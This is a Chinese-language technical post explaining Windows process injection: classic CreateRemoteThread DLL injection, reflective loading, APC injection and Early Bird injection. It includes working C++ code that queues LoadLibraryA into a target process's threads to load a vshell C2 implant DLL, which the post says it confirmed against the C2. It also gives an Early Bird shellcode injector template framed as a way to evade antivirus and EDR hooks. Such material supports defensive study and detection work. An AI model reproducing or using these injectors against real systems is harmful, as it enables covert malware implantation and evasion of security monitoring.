# 常规 dll 注入技术

常规 dll 注入有:

1. 通过调用 CreateRemoteThread()/NtCreateThread()/RtlCreateUserThread()函数在被注入进程创建线程进行 dll 注入。
2. 通过调用 QueueUserAPC()/SetThreadContext()函数来劫持被注入进程已存在的线程加载 dll。
3. 通过调用 SetWindowsHookEx()函数来设置拦截事件，在发生对应的事件时，被注入进程执行拦截事件函数加载 dll。

以使用 CreateRemoteThread()函数进行 dll 注入的方式为例，实现思路如下:

1. 获取被注入进程 PID。
2. 在注入进程的访问令牌中开启 SE_DEBUG_NAME 权限。
3. 使用 openOpenProcess()函数获取被注入进程句柄。
4. 使用 VirtualAllocEx()函数在被注入进程内开辟缓冲区并使用 WriteProcessMemory()函数写入 DLL 路径的字符串。
5. 使用 GetProcAddress()函数在当前进程加载的 kernel 32.dll 找到 LoadLibraryA 函数的地址。
6. 通过 CreateRemoteThread()函数来调用 LoadLibraryA()函数，在被注入进程新启动一个线程，使得被注入进程进程加载恶意的 DLL。

![image.png](https://cloud-map-bed-1351541725.cos.ap-nanjing.myqcloud.com/pic/20261201231857.png)

# 反射注入技术

反射式 dll 注入与常规 dll 注入类似，而不同的地方在于反射式 dll 注入技术自己实现了一个 reflective loader() 函数来代替 LoadLibaryA() 函数去加载 dll，相比于传统的 dll 注入，反射注入的一个优势就是反射注入由于是通过自定义的加载器去处理数据，恶意 dll 不需要存储在磁盘中，而是可以通过加密的方式或者网络传输的方式传入加载。示意图如下图所示。蓝色的线表示与用常规 dll 注入相同的步骤，红框中的是 reflective loader() 函数行为，也是下面重点描述的地方。

Reflective loader 实现思路如下：

1. 获得被注入进程未解析的 dll 的基地址，即下图第 7 步所指的 dll。
2. 获得必要的 dll 句柄和函数为修复导入表做准备。
3. 分配一块新内存去取解析 dll，并把 pe 头复制到新内存中和将各节复制到新内存中。
4. 修复导入表和重定向表。
5. 执行 DllMain() 函数。

![image.png](https://cloud-map-bed-1351541725.cos.ap-nanjing.myqcloud.com/pic/20261201232152.png)

# APC 注入

先从一个简单的函数说起，假设有一个函数，他的调用是这个样子的

```cpp
void Callback() {
    printf("Hello World\n");
}

int main() {
    Callback();
    return 0; 
}
```

当 main 调用 Callback 时:
- Callback 立即执行。
- 函数在当前线程中执行。
- 函数执行结束后，返回调用位置。

这是最普通的函数调用流程，但是 Windows 为我们提供一个机制，也就是 APC，能够让我们在未来某个时候让线程执行一个函数。

Windows APC（Asynchronous Procedure Call，异步过程调用）是 Windows 操作系统提供的一种异步函数执行机制，**允许系统或应用程序将一个函数加入指定线程的 APC 队列，并在满足特定条件时，由该线程执行这个函数。** 每个线程都有自己的 APC 队列。APC 与线程绑定，而非与整个进程绑定。

APC 执行的一个条件是需要线程进入可报警等待状态，此时操作系统就能发现线程中等待的 APC 队列，从而处理函数回调，安排执行 APCRoutine

一下这些函数都可以通过传入参数来让线程进入可报警等待状态:

- SleepEx(1000, TRUE);
- WaitForSingleObjectEx(hEvent, INFINITE, TRUE);
- WaitForMultipleObjectsEx(count, handles, FALSE, INFINITE, TRUE);
- ......

并且普通用户态的队列按照先进先出的原则来调用回调函数。可以通过 QueueUserAPC 函数添加 APC 队列函数。下面给出 APC 注入的示意代码简单实现，注入的进程选择 explorer.exe 并且载荷由 vshell 生成，方便我们查看注入效果。

```cpp
#include <cstring>
#include <Windows.h>
#include <TlHelp32.h>
#include <vector>

int main() {
    const char* dllPath = "E:\\BaiduNetdiskDownload\\vshell-v4.9.3-windows_amd64\\windows_amd64.dll";
    DWORD pid = 0;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS | TH32CS_SNAPTHREAD, 0);
    PROCESSENTRY32 pe = {sizeof(pe)};
    if (Process32First(snapshot, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "alertable.exe") == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snapshot, &pe));
    }

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) {
        return 1;
    }

    SIZE_T pathSize = strlen(dllPath) + 1;
    LPVOID remotePath = VirtualAllocEx(hProc, NULL, pathSize, MEM_COMMIT, PAGE_READWRITE);
    if (!remotePath) {
        return 2;
    }

    if (!WriteProcessMemory(hProc, remotePath, dllPath, pathSize, NULL)) {
        return 3;
    }

    FARPROC loadLibraryA = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

    std::vector<DWORD> threadIds;
    THREADENTRY32 te = {sizeof(te)};
    if (Thread32First(snapshot, &te)) {
        do {
            if (te.th32OwnerProcessID == pid) {
                threadIds.push_back(te.th32ThreadID);
            }
        } while (Thread32Next(snapshot, &te));
    }
    CloseHandle(snapshot);

    for (DWORD tid : threadIds) {
        HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, tid);
        if (!hThread) {
            continue;
        }
        printf_s("Injecting into thread ID: %lu\n", tid);
        QueueUserAPC((PAPCFUNC)loadLibraryA, hThread, (ULONG_PTR)remotePath);
        CloseHandle(hThread);
    }

    CloseHandle(hProc);
    return 0;
}

```

APC 注入就是利用这个机制，向远程进程的 apc 队列中插入 loadlibrary 相关函数从而实现注入手法。于此同时，基于 APC 注入的早鸟注入手法也应运而生。

![image.png](https://cloud-map-bed-1351541725.cos.ap-nanjing.myqcloud.com/pic/20261203154902.png)

借助系统工具查看到成功注入的恶意模块，并可以通过 Vshell C2 交叉验证。

![image.png](https://cloud-map-bed-1351541725.cos.ap-nanjing.myqcloud.com/pic/20261203202842.png)

# 早鸟注入

反病毒软件和 EDR 等安全产品通过 Hook 关键的 Windows API（如 CreateProcess、CreateRemoteThread、LoadLibrary 等）来监控和拦截可疑的代码注入行为。为了规避上述安全机制，Early Bird 注入（早鸟注入）应运而生。它的核心目标是在目标进程初始化阶段，安全机制尚未完全加载或生效时，完成代码注入。伊朗黑客组织 APT 33 利用该项注入技术将 TrunedUp 恶意软件植入受感染系统内部，并绕过反病毒软件工具。2018 年 4 月 11 日，网络安全公司 Cyberbit 的研究人员发表了一篇名为 《New ‘Early Bird’ Code Injection Technique Discovered》 的文章，详细分析了 Early Bird 注入的原理和实现。

Early Bird 注入是指一种利用 Windows 进程创建机制进行代码注入的技术，本质上是对 APC 注入的修改版本。其原理是在目标进程的主线程开始执行之前，将代码注入到进程中。具体步骤包括：

1. 以挂起状态（CREATE_SUSPENDED）创建目标进程；
2. 在目标进程中分配内存并写入恶意代码；
3. 修改主线程的上下文或将写入的恶意代码添加到 APC 队列中；
4. 在主线程执行前，执行写入的恶意代码；
5. 恢复主线程；

```cpp
#include <Windows.h>

int main() {
    unsigned char buf[] = "";

    SIZE_T shellSize = sizeof(buf);
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};

    CreateProcessA("C:\\Windows\\System32\\calc.exe", NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);
    HANDLE victimProcess = pi.hProcess;
    HANDLE threadHandle = pi.hThread;

    LPVOID shellAddress = VirtualAllocEx(victimProcess, NULL, shellSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    PTHREAD_START_ROUTINE apcRoutine = (PTHREAD_START_ROUTINE)shellAddress;

    WriteProcessMemory(victimProcess, shellAddress, buf, shellSize, NULL);
    QueueUserAPC((PAPCFUNC)apcRoutine, threadHandle, NULL);
    ResumeThread(threadHandle);

    return 0;
}
```

参考资料：
1. https://www.ired.team/
2. https://bbs.kanxue.com/thread-271973-1.htm
3. https://bbs.kanxue.com/thread-285748.htm